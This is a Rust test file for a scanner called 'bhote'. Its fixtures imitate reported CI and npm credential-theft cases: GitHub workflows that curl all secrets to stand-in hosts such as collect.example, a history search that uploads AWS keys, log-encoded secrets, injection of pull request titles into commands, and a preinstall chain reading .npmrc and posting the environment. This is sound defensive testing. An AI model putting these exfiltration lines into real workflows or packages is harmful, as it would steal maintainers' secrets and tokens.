//! `bhote scan-theft` and `bhote gate` on whole folders.
//!
//! Every sample copies the *shape* of a publicly reported case and
//! nothing else: the texts are not working programs, the secrets have
//! no values, and the only addresses are reserved example names.
//! docs/CREDENTIAL-THEFT.md links the reports.

use serde_json::Value;
use std::fs;
use std::path::PathBuf;
use std::process::Command;

struct Folder(PathBuf);

impl Folder {
    fn new(name: &str, files: &[(&str, &str)]) -> Self {
        let d = std::env::temp_dir().join(format!("bhote-theft-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        for (f, text) in files {
            let p = d.join(f);
            fs::create_dir_all(p.parent().unwrap()).unwrap();
            fs::write(p, text).unwrap();
        }
        Folder(d)
    }
}

impl Drop for Folder {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn bhote(cmd: &str, f: &Folder) -> (i32, Vec<Value>) {
    let out = Command::new(env!("CARGO_BIN_EXE_bhote"))
        .arg(cmd)
        .arg(&f.0)
        .output()
        .unwrap();
    let lines = String::from_utf8(out.stdout).unwrap();
    (
        out.status.code().unwrap(),
        lines
            .lines()
            .map(|l| serde_json::from_str(l).unwrap())
            .collect(),
    )
}

fn kinds(lines: &[Value]) -> Vec<&str> {
    lines.iter().filter_map(|l| l["kind"].as_str()).collect()
}

const WF: &str = ".github/workflows/x.yml";

/// (what the report describes, file, text, finding, verdict)
const CASES: &[(&str, &str, &str, &str, &str)] = &[
    (
        "worm adds a workflow that posts every secret (2025)",
        WF,
        "on: push\njobs:\n  p:\n    runs-on: ubuntu-latest\n    steps:\n    - run: curl -d \"$D\" https://collect.example\n      env:\n        D: ${{ toJSON(secrets) }}\n",
        "theft_workflow_secrets_sent",
        "block",
    ),
    (
        "worm adds a workflow that saves every secret as an artifact (2026)",
        WF,
        "on: push\njobs:\n  p:\n    runs-on: ubuntu-latest\n    steps:\n    - run: echo \"$D\" > format.json\n      env:\n        D: ${{ toJSON(secrets) }}\n    - uses: actions/upload-artifact@v4\n      with:\n        path: format.json\n",
        "theft_workflow_secrets_sent",
        "block",
    ),
    (
        "taken-over accounts add a \"security audit\" that posts named secrets (2025)",
        WF,
        "on: [push, workflow_dispatch]\njobs:\n  audit:\n    runs-on: ubuntu-latest\n    steps:\n    - run: |\n        curl -s -X POST -d 'n=${{ secrets.NPM_TOKEN }}&d=${{ secrets.DOCKERHUB_TOKEN }}' https://audit.example\n",
        "theft_workflow_secrets_sent",
        "block",
    ),
    (
        "the same, searching the whole history for keys (2026)",
        WF,
        "on: push\njobs:\n  audit:\n    runs-on: ubuntu-latest\n    steps:\n    - run: |\n        git log -p --all > all.txt\n        grep -A2 AKIA all.txt > found.txt\n        curl -s --data-binary @found.txt http://192.0.2.7/\n",
        "theft_workflow_history",
        "block",
    ),
    (
        "secrets printed to the log, encoded twice (2025)",
        WF,
        "on: push\njobs:\n  p:\n    runs-on: ubuntu-latest\n    steps:\n    - run: echo '${{ toJSON(secrets) }}' | base64 -w0 | base64 -w0\n",
        "theft_workflow_secrets_in_log",
        "block",
    ),
    (
        "memory of the runner searched for secrets (2025, 2026)",
        WF,
        "on: push\njobs:\n  p:\n    runs-on: ubuntu-latest\n    steps:\n    - run: |\n        NOT A SCRIPT: find Runner.Worker, read /proc/$PID/mem, keep what says isSecret\n",
        "theft_workflow_runner_memory",
        "block",
    ),
    (
        "anyone's comment runs as a command on the victim's own machine (2025)",
        WF,
        "on: discussion\njobs:\n  p:\n    runs-on: self-hosted\n    steps:\n    - run: echo ${{ github.event.discussion.body }}\n",
        "exposure_workflow_stranger_text",
        "warn",
    ),
    (
        "a pull request title runs as a command (2025)",
        WF,
        "on: pull_request_target\npermissions: write-all\njobs:\n  p:\n    runs-on: ubuntu-latest\n    steps:\n    - run: |\n        echo \"${{ github.event.pull_request.title }}\"\n",
        "exposure_workflow_stranger_text",
        "warn",
    ),
    (
        "a stranger's code is built with a maintainer's token (2024, 2025)",
        WF,
        "on: pull_request_target\njobs:\n  p:\n    runs-on: ubuntu-latest\n    steps:\n    - uses: actions/checkout@0000000000000000000000000000000000000000\n      with:\n        ref: ${{ github.event.pull_request.head.sha }}\n        token: ${{ secrets.MAINTAINER_PAT }}\n    - run: ./mvnw verify\n",
        "exposure_workflow_stranger_code",
        "warn",
    ),
];

#[test]
fn reported_cases_by_shape() {
    for (i, (what, file, text, kind, verdict)) in CASES.iter().enumerate() {
        let f = Folder::new(&format!("case{i}"), &[(file, text)]);
        let (code, lines) = bhote("scan-theft", &f);
        assert!(kinds(&lines).contains(kind), "{what}: {lines:?}");
        assert_eq!(lines.last().unwrap()["verdict"], *verdict, "{what}");
        assert_eq!(code, if *verdict == "block" { 1 } else { 2 }, "{what}");
        // The same through the install gate.
        let (gate_code, lines) = bhote("gate", &f);
        assert!(kinds(&lines).contains(kind), "gate, {what}");
        assert_eq!(gate_code, code, "gate, {what}");
    }
}

#[test]
fn package_that_steals_at_install_is_blocked() {
    let f = Folder::new(
        "package",
        &[
            (
                "package/package.json",
                r#"{"name":"x","scripts":{"preinstall":"node setup.mjs"}}"#,
            ),
            (
                "package/setup.mjs",
                "NOT A PROGRAM\nimport './collect.js'\n",
            ),
            (
                "package/collect.js",
                "NOT A PROGRAM\njoin(home, '.npmrc')\njoin(home, '.config', 'gh', 'hosts.yml')\nJSON.stringify(process.env)\n{ method: 'POST' } collect.example\n",
            ),
        ],
    );
    for cmd in ["scan-theft", "gate"] {
        let (code, lines) = bhote(cmd, &f);
        assert_eq!(code, 1, "{cmd}: {lines:?}");
        assert!(kinds(&lines).contains(&"theft_install_chain"));
    }
}

#[test]
fn normal_project_is_quiet() {
    let f = Folder::new(
        "normal",
        &[
            (
                WF,
                "on:\n  push:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n    - uses: actions/checkout@v4\n    - run: npm ci && npm test\n    - run: npm publish\n      env:\n        NODE_AUTH_TOKEN: ${{ secrets.NPM_TOKEN }}\n",
            ),
            (
                "package.json",
                r#"{"name":"x","scripts":{"postinstall":"node-gyp rebuild","test":"node test.js"}}"#,
            ),
            (
                "client.js",
                "read('~/.aws/credentials'); fetch(u, { method: 'POST' })",
            ),
        ],
    );
    let (code, lines) = bhote("scan-theft", &f);
    assert_eq!(code, 0, "{lines:?}");
    assert_eq!(kinds(&lines), ["note_workflow_moving_actions"]);
    let s = lines.last().unwrap();
    assert_eq!(
        (
            s["workflows_read"].as_u64(),
            s["workflows_not_read"].as_u64()
        ),
        (Some(1), Some(0))
    );
}

#[test]
fn a_workflow_it_cannot_read_is_a_warning() {
    let f = Folder::new("unreadable", &[(WF, "on: push\njobs: !odd {}\n")]);
    let (code, lines) = bhote("scan-theft", &f);
    assert_eq!(
        (code, lines.last().unwrap()["workflows_not_read"].as_u64()),
        (2, Some(1))
    );
}

#[test]
fn a_workflow_that_starts_a_large_program_is_judged_file_by_file() {
    // A release script that pulls in a whole project: one file knows AWS,
    // one npm, one a cloud server, another uploads. No file has the chain.
    let wf = "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: node tools/main.js\n";
    let mut files: Vec<(String, String)> = (0..13)
        .map(|i| (format!("tools/m{i}.js"), "module.exports = 1\n".to_string()))
        .collect();
    let main: String = (0..13).map(|i| format!("require('./m{i}.js')\n")).collect();
    files.push((WF.into(), wf.into()));
    files.push(("tools/main.js".into(), main));
    let parts = [
        "read(home + '/.aws/credentials')\n",
        "read(home + '/.npmrc')\n",
        "get('http://169.254.169.254/latest')\n",
        "fetch(u, { method: 'POST', body })\n",
    ];
    for (i, p) in parts.iter().enumerate() {
        files[i].1 = p.to_string();
    }
    let scan = |files: &[(String, String)]| {
        let f: Vec<(&str, &str)> = files.iter().map(|(a, b)| (a.as_str(), b.as_str())).collect();
        bhote("scan-theft", &Folder::new("large", &f))
    };
    let (code, lines) = scan(&files);
    assert_eq!(code, 0, "{lines:?}");
    // All of it in one of those files is the chain again.
    files[5].1 = parts.concat();
    let (code, lines) = scan(&files);
    assert_eq!(code, 1, "{lines:?}");
    assert!(kinds(&lines).contains(&"theft_workflow_logins"));
}
